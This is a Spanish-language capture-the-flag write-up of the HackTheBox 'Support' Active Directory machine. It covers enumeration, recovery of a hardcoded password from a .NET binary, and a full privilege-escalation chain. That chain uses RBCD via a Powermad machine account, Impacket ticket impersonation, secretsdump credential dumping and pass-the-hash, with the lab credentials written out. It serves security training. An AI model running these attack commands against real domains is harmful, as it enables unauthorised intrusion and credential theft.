
## Support — Writeup de HackTheBox

**Dificultad:** Fácil | **SO:** Windows | **Categoría:** Active Directory

---

## Reconocimiento

**Enumeración de Puertos**

Comenzamos con un escaneo completo de puertos TCP usando **Nmap**:

```bash
nmap -p- --open -n -Pn -T5 -sS -vvv <TARGET_IP> -oN Scan
```

<img src="/budahacksecurity/uploads/md_images/support/sup.png" style="max-width:100%; border-radius:8px;">

Para extraer únicamente los números de puertos abiertos de forma limpia:

```bash
batcat -l java Scan | awk -F '/' '/^[0-9]+\/tcp/ {printf "%s,", $1}' | sed 's/,$//'
```

<img src="/budahacksecurity/uploads/md_images/support/sup2.png" style="max-width:100%; border-radius:8px;">

Luego ejecutamos el motor de scripts de Nmap contra los puertos identificados para una enumeración de servicios más profunda.

<img src="/budahacksecurity/uploads/md_images/support/sup3.png" style="max-width:100%; border-radius:8px;">

El escaneo revela el hostname **DC** y el dominio **support.htb**. Agregamos esto a `/etc/hosts`:

```
<TARGET_IP>  DC.support.htb support.htb
```

---

## Enumeración LDAP

```bash
ldapsearch -x -s base -b "" namingcontexts -H ldap://support.htb
```

<img src="/budahacksecurity/uploads/md_images/support/sup4.png" style="max-width:100%; border-radius:8px;">

```bash
ldapsearch -x -s base -b "DC=support,DC=htb" namingcontexts -H ldap://support.htb
```

<img src="/budahacksecurity/uploads/md_images/support/sup5.png" style="max-width:100%; border-radius:8px;">

---

## Enumeración SMB

```bash
crackmapexec smb support.htb
```

<img src="/budahacksecurity/uploads/md_images/support/sup6.png" style="max-width:100%; border-radius:8px;">

```bash
crackmapexec smb support.htb --shares
```

<img src="/budahacksecurity/uploads/md_images/support/sup7.png" style="max-width:100%; border-radius:8px;">

Mientras que CrackMapExec, smbmap y enum4linux fallan al intentar obtener resultados de forma anónima, **smbclient** tiene éxito:

```bash
smbclient -N -L //support.htb
```

<img src="/budahacksecurity/uploads/md_images/support/sup8.png" style="max-width:100%; border-radius:8px;">

`ADMIN$` y `C$` deniegan el acceso, como era de esperarse:

<img src="/budahacksecurity/uploads/md_images/support/sup9.png" style="max-width:100%; border-radius:8px;">

`NETLOGON` y `SYSVOL` son visibles pero no enumerables:

<img src="/budahacksecurity/uploads/md_images/support/sup10.png" style="max-width:100%; border-radius:8px;">

El recurso compartido **`support-tools`** es accesible y contiene principalmente utilidades públicas — con una excepción notable: **`UserInfo.exe`**:

<img src="/budahacksecurity/uploads/md_images/support/sup11.png" style="max-width:100%; border-radius:8px;">

```bash
get UserInfo.exe.zip
```

<img src="/budahacksecurity/uploads/md_images/support/sup12.png" style="max-width:100%; border-radius:8px;">

El archivo comprimido contiene 12 archivos, incluyendo el binario objetivo:

<img src="/budahacksecurity/uploads/md_images/support/sup13.png" style="max-width:100%; border-radius:8px;">

El análisis del archivo confirma que se trata de un **ejecutable .NET de 32 bits**:

<img src="/budahacksecurity/uploads/md_images/support/sup14.png" style="max-width:100%; border-radius:8px;">

---

## Ingeniería Inversa de UserInfo.exe

Dado que no podemos ejecutar binarios de Windows de forma nativa en Linux, pivotamos a un entorno Windows 10:

<img src="/budahacksecurity/uploads/md_images/support/sup15.png" style="max-width:100%; border-radius:8px;">

<img src="/budahacksecurity/uploads/md_images/support/sup16.png" style="max-width:100%; border-radius:8px;">

El binario falla al conectarse. Al inspeccionar los strings confirmamos que requiere `LDAP://support.htb`:

```bash
strings --encoding l UserInfo.exe
```

<img src="/budahacksecurity/uploads/md_images/support/sup17.png" style="max-width:100%; border-radius:8px;">

Agregamos la entrada en `C:\Windows\System32\drivers\etc\hosts`:

<img src="/budahacksecurity/uploads/md_images/support/sup18.png" style="max-width:100%; border-radius:8px;">

Conectividad confirmada:

```bash
ping support.htb
```

<img src="/budahacksecurity/uploads/md_images/support/sup19.png" style="max-width:100%; border-radius:8px;">

La herramienta ahora devuelve una lista de **15 usuarios de dominio**:

<img src="/budahacksecurity/uploads/md_images/support/sup20.png" style="max-width:100%; border-radius:8px;">

### Análisis Estático con dnSpy

Cargamos el binario en **[dnSpy](https://github.com/dnSpy/dnSpy/releases/tag/v6.1.8)**:

<img src="/budahacksecurity/uploads/md_images/support/sup21.png" style="max-width:100%; border-radius:8px;">

El código decompilado revela una **contraseña codificada** hardcodeada, utilizada para autenticar la cuenta de servicio `ldap`:

<img src="/budahacksecurity/uploads/md_images/support/sup22.png" style="max-width:100%; border-radius:8px;">

Una rutina de descifrado la decodifica en tiempo de ejecución:

<img src="/budahacksecurity/uploads/md_images/support/sup23.png" style="max-width:100%; border-radius:8px;">

---

## Validación de Credenciales y Volcado LDAP

```bash
crackmapexec smb support.htb -u ldap -p 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz'
```

<img src="/budahacksecurity/uploads/md_images/support/sup24.png" style="max-width:100%; border-radius:8px;">

Con las credenciales confirmadas, realizamos un volcado LDAP autenticado:

```bash
ldapsearch -H ldap://support.htb -D "ldap@support.htb" -w '<password>' -b "DC=support,DC=htb"
```

<img src="/budahacksecurity/uploads/md_images/support/sup25.png" style="max-width:100%; border-radius:8px;">

La cadena `Ironside47pleasure40Watchful` aparece incrustada en un campo de atributo no estándar de un objeto de usuario — casi con seguridad una contraseña almacenada en el lugar equivocado. La probamos contra WinRM:

```bash
crackmapexec winrm <TARGET_IP> -u support -p 'Ironside47pleasure40Watchful'
```

<img src="/budahacksecurity/uploads/md_images/support/sup26.png" style="max-width:100%; border-radius:8px;">

Credenciales confirmadas. Establecemos una shell con **Evil-WinRM**:

```bash
evil-winrm -i <TARGET_IP> -u 'support' -p 'Ironside47pleasure40Watchful'
```

<img src="/budahacksecurity/uploads/md_images/support/sup27.png" style="max-width:100%; border-radius:8px;">

**Flag de usuario obtenida. ✓**

---

#### Escalada de Privilegios

### Enumeración con BloodHound

Subimos **SharpHound.ps1** y recolectamos datos del dominio:

```powershell
upload /home/bda/Desktop/herramientas/SharpHound.ps1
Invoke-BloodHound -CollectionMethod All -OutputDirectory C:\Users\support\Desktop
download 20260325110151_BloodHound.zip /home/bda/Desktop/
```

Después de importar los datos en BloodHound, la ruta de ataque es clara: el usuario `support` tiene **GenericAll** sobre el objeto DC, lo que habilita un ataque de **Resource-Based Constrained Delegation (RBCD)**.

### Ataque RBCD

**Paso 1 — Crear una cuenta de máquina**

Usando **Powermad**, creamos una cuenta de máquina bajo nuestro control:

```powershell
New-MachineAccount -MachineAccount bda -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

**Paso 2 — Configurar la delegación**

```powershell
Set-ADComputer dc -PrincipalsAllowedToDelegateToAccount bda$
Get-ADComputer dc -Properties PrincipalsAllowedToDelegateToAccount
```

`bda$` ahora aparece listado en `PrincipalsAllowedToDelegateToAccount` — RBCD está configurado.

**Paso 3 — Solicitar un ticket Kerberos**

Usando `getST.py` de **Impacket**, realizamos el intercambio S4U2Self/S4U2Proxy para suplantar a `Administrator`:

```bash
getST.py -spn cifs/dc.support.htb -impersonate Administrator 'support.htb/bda$:123456'
export KRB5CCNAME=Administrator@cifs_dc.support.htb@SUPPORT.HTB.ccache
```

**Paso 4 — Volcar credenciales**

```bash
secretsdump.py -k -no-pass dc.support.htb
```

**Paso 5 — Pass-the-Hash**

```bash
evil-winrm -i dc.support.htb -u Administrator -H <NTLM_HASH>
```

<img src="/budahacksecurity/uploads/md_images/support/sup28.png" style="max-width:100%; border-radius:8px;">
